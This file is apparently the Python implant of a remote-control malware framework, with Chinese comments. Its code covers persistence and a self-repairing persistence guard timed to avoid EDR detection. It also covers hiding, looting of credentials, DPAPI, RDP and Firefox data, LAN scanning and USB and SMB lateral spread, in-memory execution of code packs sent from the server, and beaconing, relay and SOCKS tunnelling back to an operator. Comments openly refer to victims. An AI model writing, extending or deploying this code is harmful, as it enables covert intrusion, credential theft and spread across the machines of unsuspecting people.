    def _cmd_kill(self, args, emit):
        emit(b"bye", eof=True)
        threading.Timer(0.5, lambda: os._exit(0)).start()

    def _cmd_persist(self, args, emit):
        method = args.get("method", "auto")
        try:
            msg = ops.persist(method)
            emit(msg.encode(), eof=True)
        except Exception as exc:
            emit(("持久化失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_evtpersist(self, args, emit):
        # action=add|del|list，trigger=boot|logon|power|net|usb|rdp|process|all
        try:
            msg, ok = ops.evt_persist(
                action=(args.get("action") or "list").lower(),
                trigger=(args.get("trigger") or "").lower(),
                cmdline=args.get("path") or None,
                ru=args.get("ru") or None,
            )
            emit((msg + "\n").encode(), eof=True, status=0 if ok else 3)
        except Exception as exc:
            emit(("事件驻留失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_unpersist(self, args, emit):
        try:
            done, failed = ops.unpersist()
            msg = "已清除: " + (", ".join(done) if done else "无")
            if failed:
                # 残留必须让操作员看见。早期实现把所有条目无条件从痕迹里
                # 抹掉，删失败也报「已清除」，机器上留个谁都清不掉的自启动。
                msg += "\n残留(需手动处理): " + "; ".join(failed)
            emit((msg + "\n").encode(), eof=True,
                 status=3 if failed else 0)
        except Exception as exc:
            emit(("清除失败: %s" % exc).encode(), eof=True, status=3)

    # ------------------------------------------------------------- 隐蔽 --
    def _cmd_hide(self, args, emit):
        try:
            dst, notes = ops.hide_and_relocate(args.get("dir") or None)
            emit(("隐藏完成 -> %s\n  %s\n" % (dst, "\n  ".join(notes))).encode(),
                 eof=True)
        except Exception as exc:
            emit(("隐藏失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_loot(self, args, emit):
        # what=all|session|cred|dpapi|rdp|firefox
        try:
            import post
            msg = post.loot(
                what=(args.get("what") or "all"),
                session=args.get("session") or 0,
                dest=args.get("dest") or 0,
                show=(args.get("show") or "").lower() in ("1", "true", "yes"),
            )
            emit(msg.encode(), eof=True)
        except Exception as exc:
            emit(("后渗透失败: %s: %s" % (type(exc).__name__, exc)).encode(),
                 eof=True, status=3)

    def _cmd_packinfo(self, args, emit):
        exe, self_path = ops._self_paths()
        info = {
            "argv0": self_path,
            "raw_argv0": os.path.abspath(sys.argv[0]) if sys.argv else "",
            "exe": exe,
            "frozen": bool(getattr(sys, "frozen", False)),
            "packed": bool(self.cfg.get("packed")),
            "build_id": self.cfg.get("build_id", "")[:16],
            "transport": self.cfg.get("transport"),
            "mode": self.cfg.get("mode"),
            "sleep": self.cfg.get("sleep"),
            "jitter": self.cfg.get("jitter"),
            "persisted": os.path.exists(ops._PERSIST_MARKS),
            "persist_marks": ops._load_marks(),
            "python": sys.version.split()[0],
            "lite": bool(self.cfg.get("lite")),
            "packs": sorted(self.packs),
            "base_cmds": sorted(
                n[5:] for n in dir(self) if n.startswith("_cmd_")),
        }
        emit(json.dumps(info, ensure_ascii=False, indent=2).encode(), eof=True)

    # --------------------------------------------------------- 能力扩展 --
    def _cmd_extend(self, args, emit):
        """运行时加载能力包，把新命令注入 Executor。

        args: load=<包名> src=<lzma压缩源码>
        服务端在 /api/extend 里把包源码压缩后随任务下发，
        植入体解压 -> compile -> exec 到独立命名空间 -> 注册命令。
        磁盘上不留任何文件，卸载时直接从 __dict__ 摘掉。
        """
        action = (args.get("action") or "load").lower()
        name = (args.get("name") or "").strip().lower()

        if action == "list":
            if not self.packs:
                emit("未加载任何能力包\n".encode(), eof=True)
            else:
                lines = []
                for n, info in sorted(self.packs.items()):
                    lines.append("%-10s %s" % (n, ",".join(info["cmds"])))
                emit(("\n".join(lines) + "\n").encode(), eof=True)
            return

        if action == "unload":
            if name not in self.packs:
                emit(("未加载: %s\n" % name).encode(), eof=True, status=3)
                return
            cmds = self.packs.pop(name)["cmds"]
            for c in cmds:
                self.__dict__.pop("_cmd_" + c, None)
            emit(("已卸载 %s，移除命令: %s\n" % (name, ", ".join(cmds))).encode(),
                 eof=True)
            return

        # ---- load ----
        blob = args.get("src")
        if not blob:
            emit("缺少 src（能力包源码）\n".encode(), eof=True, status=3)
            return
        if isinstance(blob, str):
            blob = blob.encode("latin-1")

        try:
            import lzma as _lzma
            src = _lzma.decompress(blob).decode("utf-8")
        except Exception:
            try:
                src = blob.decode("utf-8")
            except Exception as exc:
                emit(("解压失败: %s\n" % exc).encode(), eof=True, status=3)
                return

        try:
            code = compile(src, "<pack:%s>" % (name or "?"), "exec")
            ns = {"__name__": "yj_pack_" + (name or "anon"), "__builtins__": __builtins__}
            exec(code, ns)
        except Exception as exc:
            emit(("编译/执行失败: %s: %s\n" % (type(exc).__name__, exc)).encode(),
                 eof=True, status=3)
            return

        table = ns.get("COMMANDS") or {}
        if not isinstance(table, dict) or not table:
            emit("包内未定义 COMMANDS\n".encode(), eof=True, status=3)
            return

        registered = []
        for cname, fn in table.items():
            if not callable(fn):
                continue

            def make(f, self_=self):
                def wrapper(a, e):
                    # 能力包里的函数写的是 emit(b"...")，不带 eof，
                    # 若原样透传，任务在服务端永远停在 status=1（运行中），
                    # 操作端会一直等到超时。这里包一层：函数返回后补发 eof。
                    state = {"done": False}

                    def emit2(data, eof=False, status=0):
                        if eof:
                            state["done"] = True
                        return e(data, eof=eof, status=status)

                    try:
                        f(self_, a, emit2)
                    except Exception as exc:
                        if not state["done"]:
                            state["done"] = True
                            e(("能力包 %s 执行异常: %s: %s"
                               % (getattr(f, "__name__", "?"),
                                  type(exc).__name__, exc)).encode(),
                              eof=True, status=3)
                        return
                    if not state["done"]:
                        e(b"", eof=True)
                return wrapper

            setattr(self, "_cmd_" + cname, make(fn))
            registered.append(cname)

        self.packs[name or "anon"] = {"ns": ns, "cmds": registered}
        emit(("已加载 %s：%s\n" % (name or "anon", ", ".join(sorted(registered)))).encode(),
             eof=True)

    def _cmd_packs(self, args, emit):
        if not self.packs:
            emit("未加载任何能力包。用 extend action=load name=<包名> 加载。\n".encode(),
                 eof=True)
            return
        lines = []
        for n, info in sorted(self.packs.items()):
            lines.append("%-10s %s" % (n, ", ".join(info["cmds"])))
        emit(("\n".join(lines) + "\n").encode(), eof=True)


    # ------------------------------------------------------------- 传播 --
    def _cmd_spread(self, args, emit):
        mode = (args.get("mode") or "lan").lower()
        if mode == "lan":
            cidr = args.get("cidr") or None
            timeout = float(args.get("timeout") or 0.6)
            res = ops.lan_scan(cidr=cidr, timeout=timeout)
            lines = ["本机 %s  网段 %s  存活 %d 台"
                     % (res["local_ip"], res["segment"], len(res["hosts"])), ""]
            for h in res["hosts"]:
                lines.append("%-15s  开放: %s"
                             % (h["ip"], ",".join(str(p) for p in h["ports"])))
            emit(("\n".join(lines) + "\n").encode(), eof=True)
            return
        if mode == "usb":
            msg = ops.usb_spread(poll=int(args.get("poll") or 30))
            emit((msg + "\n").encode(), eof=True)
            return
        if mode == "smb":
            host = args.get("host")
            if not host:
                emit("缺少 host=<IP>\n".encode(), eof=True, status=3)
                return
            res = ops.smb_lateral(host, user=args.get("user", ""),
                                  password=args.get("pass", ""),
                                  payload=args.get("payload") or None,
                                  share=args.get("share") or "ADMIN$")
            lines = ["SMB 横向 %s -> %s" % (host, "成功" if res["ok"] else "失败")]
            for name, rc, out in res["steps"]:
                lines.append("  [%s] rc=%s %s" % (name, rc, out))
            emit(("\n".join(lines) + "\n").encode(), eof=True,
                 status=0 if res["ok"] else 3)
            return
        emit(("未知 spread 模式: %s（可用 lan / usb / smb）\n" % mode).encode(),
             eof=True, status=3)



# ============================================================ 主循环 ====
class Agent:
    def __init__(self, cfg):
        self.cfg = cfg
        self.psk = derive_psk(base64.b64decode(cfg["server_pub"]),
                              base64.b64decode(cfg["build_token"]))
        self.executor = Executor(cfg)
        self.sleep = cfg_int(cfg, "sleep", 5)
        self.jitter = cfg_int(cfg, "jitter", 20)
        self.mode = cfg.get("mode", "session")
        self.running = True
        self.transport = None
        self.registered = False
        self.kill_date = cfg.get("kill_date", "")
        # 常驻看护只允许起一条，避免重连时叠加出多条看护线程
        self._guard_started = False
        # 已执行过的 task_id。服务端 requeue_stale 会在重连时把
        # 「发出去了但没等到结果」的任务退回队列重发——如果目标机其实
        # 执行了、只是结果丢了（断线、半开连接），命令会跑第二遍。
        # 用集合挡一道：见过就只补发结果、不重复执行。
        # 上限 512 条，FIFO 淘汰，长跑进程不会无限吃内存。
        self._done_ids = set()
        self._done_order = []

    # ----------------------------------------------------------- 传输选择 --
    def _make_transport(self):
        t = self.cfg.get("transport", "tcp")
        # https 必须落到 HttpTransport。原来这里写的是
        #   if t in ("tcp", "https"): return TcpTransport(...)
        # 分支在前，https 永远进不到下面那行，实际跑的是「TLS 包裹裸协议」。
        # 而 C# 侧 MakeTransport 里 https 走的是 HttpTransport，
        # 同一个 --transport https 在两种语言下行为完全不同。
        # 服务端 https_port 默认 0、tls_cert 默认空，Python 轨选 https
        # 会静默连不上，且报错只说「连接失败」，看不出是语义分叉。
        if t == "tcp":
            return TcpTransport(self.cfg, self.psk)
        if t in ("http", "https"):
            return HttpTransport(self.cfg, self.psk)
        if t == "dns":
            return DnsTransport(self.cfg, self.psk)
        return TcpTransport(self.cfg, self.psk)

    # ------------------------------------------------------------ 注册包 --
    def _register_body(self):
        return {
            "hostname": socket.gethostname(),
            "username": _username(),
            "os": platform.system(),
            "arch": platform.machine(),
            "pid": os.getpid(),
            "sleep": self.sleep,
            "jitter": self.jitter,
            "parent": self.cfg.get("parent", ""),
            # 版本号只维护 yitian/__init__.py 一处；这里原先写死 1.0.0，
            # 发版时漏改，Linux 会话在分控里一直显示旧版本。
            "ver": "%s-py" % __version__,
            # 上报载荷轨。C# 版注册包里带 "cs"，这里补上 "py"。
            # 图形界面靠这个字段决定哪些命令按钮该亮——Python 轨没有
            # 内核层、注入、提权那一套，不分轨的话操作员会一直点到
            # 「未知命令」。
            "lang": "py",
            # 和 C# 轨保持同一份语义：握手 HELLO 里已经带过一次，这里再报
            # 一次是给「HTTP/DNS 握手与 REGISTER 之间服务端重启过」兜底。
            # 那种情况下服务端内存里的会话是新建的、host_uid 为空，
            # 只能靠注册包补齐，否则这条会话重启前后 id 派生规则不一致。
            "host_uid": _host_uid().hex(),
        }

    # ------------------------------------------------------------- 运行 --
    def run(self):
        if self.kill_date:
            if time.strftime("%Y-%m-%d") > self.kill_date:
                return
        self._bootstrap_residency()
        self._start_guard()
        while self.running:
            try:
                self.transport = self._make_transport()
                self.transport.connect()
                if self.cfg.get("relay_port"):
                    self._start_relay_parent(self.cfg["relay_port"])
                if self.mode == "session" and isinstance(self.transport, TcpTransport):
                    self._session_loop()
                else:
                    self._beacon_loop()
            except Exception as exc:
                if self.cfg.get("debug"):
                    sys.stderr.write("[agent] %s: %s\n" % (type(exc).__name__, exc))
            finally:
                try:
                    if self.transport:
                        self.transport.close()
                except Exception:
                    pass
            self._backoff()

    def _backoff(self):
        base = max(1, self.sleep)
        j = random.uniform(0, max(0, min(99, self.jitter)) / 100.0)
        time.sleep(base * (1 + j))

    # --------------------------------------------------------- 首次驻留 --
    def _bootstrap_residency(self):
        """按构建期配置在首次运行时自动完成驻留动作。

        失败一律静默：驻留是加分项，不能因为权限不足导致植入体不干活。

        判据必须是「真实持久化点是否还在」（ops.already_resident），
        而不是「痕迹文件是否存在」。后者只是台账：
            * 台账被清理工具删掉、自启动项却还在 -> 误判「没装过」->
              重复安装，机器上堆出多个启动项与多份启动目录副本；
            * 台账在、自启动项已被杀软摘掉 -> 误判「装好了」-> 永不补装，
              重启即失联。
        C# 侧（YjAgent.AutoReside）对此有同样的结论：用实际位置判断，
        不用落标记文件。
        """
        try:
            if ops.already_resident():
                if self.cfg.get("debug"):
                    sys.stderr.write("[agent] bootstrap: 已驻留，跳过\n")
                return
            if self.cfg.get("autohide"):
                ops.hide_and_relocate()
                return
            if self.cfg.get("autopersist"):
                ops.persist(self.cfg.get("persist_method") or "auto")
        except Exception as exc:
            if self.cfg.get("debug"):
                sys.stderr.write("[agent] bootstrap: %s\n" % exc)

    # --------------------------------------------------------- 常驻看护 --
    def _start_guard(self):
        """起一条低频自愈线程：驻留被清就补回去。

        一次性驻留在真实环境里会被持续对抗，清理工具删启动项、
        杀软隔离驻留副本、用户手动取消计划任务。没有看护就等于
        「掉一次线就永久失联，除非受害者再点一次样本」。

        周期取 120~200 秒随机：固定周期本身是行为特征（EDR 会看
        「每 N 秒一次注册表写入」这种节律）。每轮只做读操作，
        只有发现缺失才写，正常机器上开销可忽略。

        只在构建期开了 autopersist / autohide 时才起，且全程静默
        看护失败不能影响主循环。
        """
        if not (self.cfg.get("autopersist") or self.cfg.get("autohide")):
            return
        if getattr(self, "_guard_started", False):
            return
        self._guard_started = True

        def loop():
            while self.running:
                time.sleep(random.uniform(120, 200))
                if not self.running:
                    return
                try:
                    notes = ops.repair_missing()
                    if notes and self.cfg.get("debug"):
                        sys.stderr.write("[agent] guard: %s\n" % "; ".join(notes))
                except Exception as exc:
                    if self.cfg.get("debug"):
                        sys.stderr.write("[agent] guard: %r\n" % (exc,))

        threading.Thread(target=loop, daemon=True).start()

    # ------------------------------------------------------ session 模式 --
    def _session_loop(self):
        """长连接模式：注册 -> 心跳 -> 读线程分发任务。

        返回即表示这条连接已断，由 run() 退避后重连。

        注意这里不能把 self.running 置 False。早期实现如此，后果是：
        读线程一死（WiFi 切换、休眠唤醒、服务端重启、中间设备掐连接），
        running 变 False，run() 的 while 循环立刻退出、进程结束
        一次网络抖动就永久失联，只能等受害者重新点样本。C# 侧
        （Agent.Run）只在该字段被显式关闭时才退出，断线一律重连，
        两边行为必须一致。
        """
        tr = self.transport
        tr.send_frame(envelope(MSG_REGISTER, self._register_body()))
        # 启动读线程
        def on_env(env):
            self._handle_env(env, push=True)
        th = threading.Thread(target=tr.read_loop, args=(on_env,), daemon=True)
        th.start()
        # 心跳
        while self.running and th.is_alive():
            time.sleep(max(1, self.sleep))
            try:
                tr.send_frame(envelope(MSG_PING, {"ts": int(time.time())}))
            except Exception:
                break

    # ------------------------------------------------------- beacon 模式 --
    def _beacon_loop(self):
        """纯拉模式：注册 -> 轮询 -> 执行 -> 回传。

        注意：HTTP/DNS 传输没有 send_frame，所有上行都必须走 roundtrip。
        早期版本在这里误用 send_frame，导致 AttributeError 被外层捕获后
        反复重连（表现为「上线但收不到任务」）。
        """
        tr = self.transport
        envs = tr.roundtrip(envelope(MSG_REGISTER, self._register_body()))
        for e in envs:
            self._handle_env(e, push=False)
        while self.running:
            time.sleep(self._jittered_sleep())
            envs = tr.roundtrip(envelope(MSG_POLL, {"ts": int(time.time())}))
            for e in envs:
                self._handle_env(e, push=True)

    # ------------------------------------------------------- P2P 父节点 --
    def _start_relay_parent(self, listen_port):
        """作为父节点监听子植入体的 TCP 连接，把字节流转发给服务端。

        子连接不做任何解密：原始字节流原样封进 MSG_RELAY(data) 上行，
        服务端在 listeners.serve_relay 里当成一条虚拟 TCP 连接完成握手。
        这样「父」只是一个字节泵，不接触子会话密钥。
        """
        if not listen_port:
            return None

        def accept_loop():
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                s.bind(("0.0.0.0", int(listen_port)))
                s.listen(16)
            except Exception as exc:
                if self.cfg.get("debug"):
                    sys.stderr.write("[agent] relay listen 失败: %s\n" % exc)
                return
            while self.running:
                try:
                    c, _ = s.accept()
                except OSError:
                    return
                threading.Thread(target=pump_child, args=(c,), daemon=True).start()

        def pump_child(c):
            rid = "r" + os.urandom(4).hex()
            self.transport.send_frame(envelope(MSG_RELAY, {
                "rid": rid, "action": "open"}))
            self.executor.streams[rid] = c

            def reader():
                while self.running:
                    try:
                        data = c.recv(16384)
                    except Exception:
                        break
                    if not data:
                        break
                    try:
                        self.transport.send_frame(envelope(MSG_RELAY, {
                            "rid": rid, "action": "data", "data": data}))
                    except Exception:
                        break
                try:
                    self.transport.send_frame(envelope(MSG_RELAY, {
                        "rid": rid, "action": "close"}))
                except Exception:
                    pass
                self.executor.streams.pop(rid, None)
                try:
                    c.close()
                except Exception:
                    pass

            threading.Thread(target=reader, daemon=True).start()

        threading.Thread(target=accept_loop, daemon=True).start()
        return listen_port

    def _jittered_sleep(self):
        base = max(1, self.sleep)
        j = random.uniform(0, max(0, min(99, self.jitter)) / 100.0)
        return base * (1 + j)

    # --------------------------------------------------------- 信封处理 --
    def _handle_env(self, env, push=True):
        """分发单条信封。

        整个函数必须自己兜住异常，不能让它冒到调用方：
          * session 模式的 read_loop 已经有一层 try/except 包着 on_env；
          * 但 beacon 模式（_beacon_loop）是直接 for e in envs: self._handle_env(e)，
            没有保护。一旦某条信封里的字段畸形（服务端版本不一致、
            sleep 被写成 "abc"、args 里 port 是字符串），int() 抛 ValueError
            就会把整轮轮询炸掉，这一批 envs 里排在后面的任务全部丢失。
            而服务端已经把状态标成「已下发」，永远不会重发。
        所以这里逐条兜住，坏一条只丢一条。
        """
        try:
            self._dispatch_env(env)
        except Exception as exc:
            if self.cfg.get("debug"):
                sys.stderr.write("[agent] dispatch %r: %r\n" % (
                    env.get("t") if isinstance(env, dict) else env, exc))

    def _dispatch_env(self, env):
        t = env.get("t")
        if t == MSG_TASK:
            for task in env["b"].get("tasks", []):
                # 单个任务出错不能影响同批次的其它任务
                try:
                    self._exec_task(task)
                except Exception as exc:
                    if self.cfg.get("debug"):
                        sys.stderr.write("[agent] task %r: %r\n" % (
                            task.get("id"), exc))
        elif t == MSG_STREAM:
            self._handle_stream(env["b"])
        elif t == MSG_PONG:
            pass
        elif t == MSG_REGISTER_ACK:
            self.registered = True
            if "sleep" in env["b"]:
                # 服务端下发的 sleep 必须校验：它是后续 _backoff 的基数，
                # 被写成字符串或负数会让重连退避失效（甚至负数 sleep 抛
                # ValueError 直接打死循环）。非法值保持原值不动。
                try:
                    v = int(env["b"]["sleep"])
                    if v > 0:
                        self.sleep = v
                except (TypeError, ValueError):
                    pass
        elif t == MSG_ERROR:
            if self.cfg.get("debug"):
                sys.stderr.write("[agent] server: %s\n" % env["b"].get("msg"))
        elif t == MSG_RELAY:
            self._handle_relay(env["b"])

    # ------------------------------------------------------- P2P 子节点 --
    def _handle_relay(self, body):
        """父节点角色收到服务端下发的 RELAY(data)：写进对应子连接。"""
        rid = body.get("rid")
        act = body.get("action")
        c = self.executor.streams.get(rid)
        if act == "data" and c:
            try:
                c.sendall(body.get("data") or b"")
            except Exception:
                pass
        elif act == "close" and c:
            try:
                c.close()
            except Exception:
                pass
            self.executor.streams.pop(rid, None)

    def _exec_task(self, task):
        tid = task.get("id")
        cmd = task.get("cmd")
        args = task.get("args") or {}

        # 幂等：同一个 task_id 只执行一次。
        #
        # 服务端那层锁（core._take_tasks 里的 with sess.lock）只能保证
        # 「同一批不会被两个并发 poll 各取一次」，管不了这种情况：
        # 任务已经写进连接、目标机也执行了，但结果帧在回来的路上丢了
        # （断线 / 半开连接 / 主循环卡住）。服务端 requeue_stale 会把它
        # 退回队列重发，目标机收到同一个 id 再跑一遍。
        # 对 rm、format、persist 这类命令，跑两遍不是「重复」而是事故。
        #
        # 重复投递时回一条 status=0 的空结果，让服务端把任务置成完成，
        # 不至于永远停在「已发送」。
        if tid is not None:
            if tid in self._done_ids:
                try:
                    if isinstance(self.transport, TcpTransport):
                        self.transport.send_frame(envelope(MSG_RESULT, {
                            "task_id": tid, "data": b"", "eof": True,
                            "status": 0}))
                except Exception:
                    pass
                return
            self._done_ids.add(tid)
            self._done_order.append(tid)
            if len(self._done_order) > 512:
                old = self._done_order.pop(0)
                self._done_ids.discard(old)

        def emit(data, eof=False, status=0):
            payload = {"task_id": tid, "data": data, "eof": eof, "status": status}
            try:
                if isinstance(self.transport, TcpTransport):
                    self.transport.send_frame(envelope(MSG_RESULT, payload))
                else:
                    # beacon 模式：结果随下次轮询带回
                    self.transport.roundtrip(envelope(MSG_RESULT, payload))
            except Exception:
                pass

        if cmd == "socks_open":
            self._open_socks(tid, args, emit)
            return
        threading.Thread(target=self.executor.run, args=(cmd, args, emit),
                         daemon=True).start()

    # --------------------------------------------------------- SOCKS 流 --
    def _open_socks(self, tid, args, emit):
        # port 来自服务端下发的任务参数，可能是字符串 / None / 缺失。
        # 裸 int() 抛 ValueError 会把整批任务一起带走，且服务端在收到 status
        # 之前不会给 SOCKS 客户端回 REP，客户端只能干等到超时。
        sid = args.get("stream")
        host = args.get("host")
        try:
            port = int(args.get("port", 0))
            if not (0 < port < 65536):
                raise ValueError("端口越界: %r" % (port,))
            if not host:
                raise ValueError("缺少 host")
        except (TypeError, ValueError) as exc:
            self._send_stream_status(sid, False)
            emit(("socks 参数非法: %s" % exc).encode(), eof=True, status=3)
            return
        try:
            s = socket.create_connection((host, port), timeout=15)
        except Exception as exc:
            # 必须回报 fail：服务端在拿到状态之前不会给 SOCKS 客户端回 REP，
            # 不报就会一直等到 20 秒超时，客户端看到的是「连接超时」而不是
            # 「连接被拒绝」，排查时会误判成链路问题。
            self._send_stream_status(sid, False)
            emit(("socks 连接失败: %s" % exc).encode(), eof=True, status=3)
            return
        self.executor.streams[sid] = s
        self._send_stream_status(sid, True)

        def pump():
            while True:
                try:
                    data = s.recv(16384)
                except Exception:
                    break
                if not data:
                    break
                self._send_stream(sid, data)
            self._send_stream(sid, b"", close=True)
            try:
                s.close()
            except Exception:
                pass
            self.executor.streams.pop(sid, None)

        threading.Thread(target=pump, daemon=True).start()
        emit(b"", eof=False)

    def _send_stream_status(self, sid, ok):
        """回报流的建立结果。服务端靠它决定 SOCKS5 的 REP 码。"""
        body = {"stream": sid, "status": "ok" if ok else "fail"}
        try:
            if isinstance(self.transport, TcpTransport):
                self.transport.send_frame(envelope(MSG_STREAM, body))
            else:
                self.transport.roundtrip(envelope(MSG_STREAM, body))
        except Exception:
            pass

    def _handle_stream(self, body):
        sid = body.get("stream")
        if body.get("action") == "open" and body.get("kind") == "socks":
            # 服务端要求开流。这里的 emit 不能是空 lambda，失败要能回传。
            # 否则服务端只能干等超时。
            def _emit(data, eof=False, status=2):
                if eof and status == 3:
                    try:
                        self._send_stream_status(sid, False)
                    except Exception:
                        pass
            self._open_socks(0, body, _emit)
            return
        s = self.executor.streams.get(sid)
        if not s:
            return
        data = body.get("data", b"")
        if data:
            try:
                s.sendall(data)
            except Exception:
                pass
        if body.get("close"):
            try:
                s.close()
            except Exception:
                pass
            self.executor.streams.pop(sid, None)

    def _send_stream(self, sid, data, close=False):
        try:
            if isinstance(self.transport, TcpTransport):
                self.transport.send_frame(envelope(MSG_STREAM, {
                    "stream": sid, "data": data, "close": close}))
            else:
                self.transport.roundtrip(envelope(MSG_STREAM, {
                    "stream": sid, "data": data, "close": close}))
        except Exception:
            pass


# ============================================================ 辅助函数 ====
_HOST_UID = [None]


def _client_sid(build_id):
    """HTTP/DNS 植入体自报的会话名：有 host_uid 走第三档，否则退回第一档。

    服务端握手建会话时按同一规则派生会话 id（v3 客户端用 host_uid 派生），
    两边必须一致，否则植入体轮询时带的 X-Yj-Session / DNS 前缀对不上号，
    表现是握手成功、上线成功，之后每条命令都超时。
    """
    uid = _host_uid()
    if uid:
        return session_id_for_host(build_id, uid)
    return session_id_for(build_id)


def _host_uid():
    """这台机器的指纹，16 字节，进握手 HELLO 时用来和同 NAT 的另一台区分。

    为什么要这东西：会话键是 build_id 派生的，同一份载荷投到两台机器上
    算出来一模一样。两台机器如果在同一个 NAT 出口后面（同一个办公室、
    同一个 4G 基站），连来源 IP 都一样，服务端只能把它们并成一条会话，
    然后两台来回抢通道，控制台里永远只剩一台。

    原料按平台挑，共同要求是「同机稳定、跨机不同、只读」：

    - Linux：/etc/machine-id，systemd 装机时生成，容器里也基本都有。
      退回 dbus 那份（老发行版路径不同）。
    - Windows：注册表 MachineGuid，装机时生成。
    - 兜底：uuid.getnode() 拿网卡 MAC。MAC 能被改、虚拟机能克隆，
      但在前两条都拿不到时它比「没有」强——至少同一台机器重启后一致。

    再拌上当前用户：同一台机器上 Administrator 提权跑的和普通用户跑的
    是两个独立会话，不拌的话两者会撞成一条，命令结果串台。

    结果缓存：注册和每次重连都要用，注册表读一次就够了，且这台机器
    运行期间不会变。
    """
    if _HOST_UID[0] is not None:
        return _HOST_UID[0]
    raw = b""
    try:
        if os.name == "nt":
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                                r"SOFTWARE\Microsoft\Cryptography", 0,
                                winreg.KEY_READ | getattr(winreg, "KEY_WOW64_64KEY", 0)) as k:
                raw = str(winreg.QueryValueEx(k, "MachineGuid")[0]).encode("utf-8", "replace")
        else:
            for p in ("/etc/machine-id", "/var/lib/dbus/machine-id"):
                try:
                    with open(p, "rb") as f:
                        raw = f.read(64).strip()
                    if raw:
                        break
                except Exception:
                    continue
    except Exception:
        raw = b""
    if not raw:
        try:
            import uuid
            raw = ("mac:%012x" % uuid.getnode()).encode("ascii")
        except Exception:
            raw = b""
    try:
        uid = derive_host_uid(raw, _username().encode("utf-8", "replace"))
    except Exception:
        uid = b""
    _HOST_UID[0] = uid
    return uid


def _username():
    for k in ("USERNAME", "USER", "LOGNAME"):
        if os.environ.get(k):
            return os.environ[k]
    try:
        import getpass
        return getpass.getuser()
    except Exception:
        return "?"


def _primary_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def _iter_pids():
    if os.name == "nt":
        return []
    try:
        return [int(p) for p in os.listdir("/proc") if p.isdigit()]
    except Exception:
        return []


def install_persistence(method="auto"):
    """兼容旧调用点：实现已迁移到 ops.persist。"""
    return ops.persist(method)


_LOCK_HANDLE = [None]


def _single_instance_lock(build_id=""):
    """单实例锁：同一 build 只允许一个植入体进程存活。

    计划任务每 5 分钟拉起一次，若不做互斥会不断新建连接、覆盖同一
    session（session_id 由 build_id 确定性派生），任务结果可能落到
    已被替换的连接上。用命名互斥体（Windows）或 flock（POSIX）解决。

    锁名必须按 build_id 区分：父节点与子节点是两份不同 build，
    若共用一把锁，子节点会被父节点挡掉（P2P 级联直接失效）。

    返回持有的句柄；返回 None 表示已有实例在跑，应当立刻退出。
    """
    if _LOCK_HANDLE[0] is not None:
        return _LOCK_HANDLE[0]
    if not build_id:
        try:
            from ._config import CFG
            build_id = CFG.get("build_id", "")
        except Exception:
            build_id = ""
    # build_id 在 cfg 里是 base64 字符串（builder 侧
    # base64.b64encode(spec.build_id).decode()），不是 hex。
    # 直接切片当文件名有两个问题：base64 字符集含 '/'，切片后可能出现
    # "lWpF8IV/A/Or9YqJ" 这种带路径分隔符的名字，拼进 os.path.join 后被当成子目录；
    #      FileNotFoundError: '/tmp/yitian_lWpF8IV/A/Or9YqJ.lock'。
    # '+' 在某些文件系统与共享目录上也不安全。
    # 统一改成按内容取 sha256 十六进制，只留 [0-9a-f]，任何平台都安全，
    # 且同一 build_id 仍稳定映射到同一把锁。
    _bid = build_id or ""
    if _bid:
        import hashlib as _hl
        tag = "yitian_" + _hl.sha256(_bid.encode("utf-8", "surrogatepass")).hexdigest()[:16]
    else:
        tag = "yitian_default"

    if os.name == "nt":
        import ctypes
        from ctypes import wintypes
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
        kernel32.CreateMutexW.restype = wintypes.HANDLE
        kernel32.CreateMutexW.argtypes = [wintypes.LPVOID, wintypes.BOOL,
                                          wintypes.LPCWSTR]
        handle = kernel32.CreateMutexW(None, False, "Global\\" + tag)
        err = ctypes.get_last_error()
        if not handle or err == 183:      # ERROR_ALREADY_EXISTS
            return None
        _LOCK_HANDLE[0] = handle
        return handle
    else:
        import fcntl
        path = os.path.join(tempfile.gettempdir(), tag + ".lock")
        fh = open(path, "w")
        try:
            fcntl.flock(fh, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except Exception:
            fh.close()
            return None
        _LOCK_HANDLE[0] = fh
        return fh


def _supervised():
    """当前进程是否由 systemd / launchd 之类的服务管理器拉起。

    systemd 会为它启动的每个服务注入 INVOCATION_ID（>=232）与
    JOURNAL_STREAM；手动 `python3 x.py` 不会有这两个变量。
    这个判据用来决定「锁冲突时该退出还是该待机」，见 main()。
    """
    return bool(os.environ.get("INVOCATION_ID") or os.environ.get("JOURNAL_STREAM"))


def main(cfg=None):
    if cfg is None:
        cfg = {}
    # 把 build_id 注入 ops：持久化台账与隐藏副本名都按 build 隔离。
    # 必须在任何 ops 调用之前完成，否则 already_resident() 会读到别的
    # build 的台账、误判「已驻留」而跳过 hide/persist（实测故障：
    # 第二个载荷上线后 systemd unit 仍指向上一版已删的副本，重启即失联）。
    try:
        ops.set_build_id(cfg.get("build_id", "") or "")
    except Exception:
        pass

    bid = cfg.get("build_id", "") or ""
    if os.environ.get("YJ_NO_LOCK") != "1":
        lock = _single_instance_lock(bid)
        if lock is None:
            # 锁冲突 = 同一台机器上已经有一份自己在跑。
            #
            # 这里的处理分两种情况，必须分开，否则两头都出问题：
            #
            # (1) 手动重复执行（操作员又跑了一遍样本、或一行命令被执行两次）
            #     直接返回。留一个待机进程纯属浪费，还会让操作员以为
            #     「命令卡住了」。
            #
            # (2) 由 systemd 拉起：不能直接返回。
            #     Restart=always 加锁冲突立刻 exit(0) 会形成重启风暴；
            #     换 Restart=on-failure 则进程一退出 unit 就变 inactive，
            #     systemd 不再看护，载荷被 kill 后没人拉起。
            #
            #     正确做法是原地待机当热备：systemd 眼里一直 active，
            #     每 15 秒试一次锁，主实例一死就地接管并重新握手。
            #     接管延迟最多 15 秒，且没有 fork/exec、不刷日志。
            if not _supervised():
                return
            while True:
                # 带抖动：万一有两个待机进程，不要锁步争抢
                time.sleep(12 + random.uniform(0, 6))
                lock = _single_instance_lock(bid)
                if lock is not None:
                    break
    Agent(cfg).run()


if __name__ == "__main__":
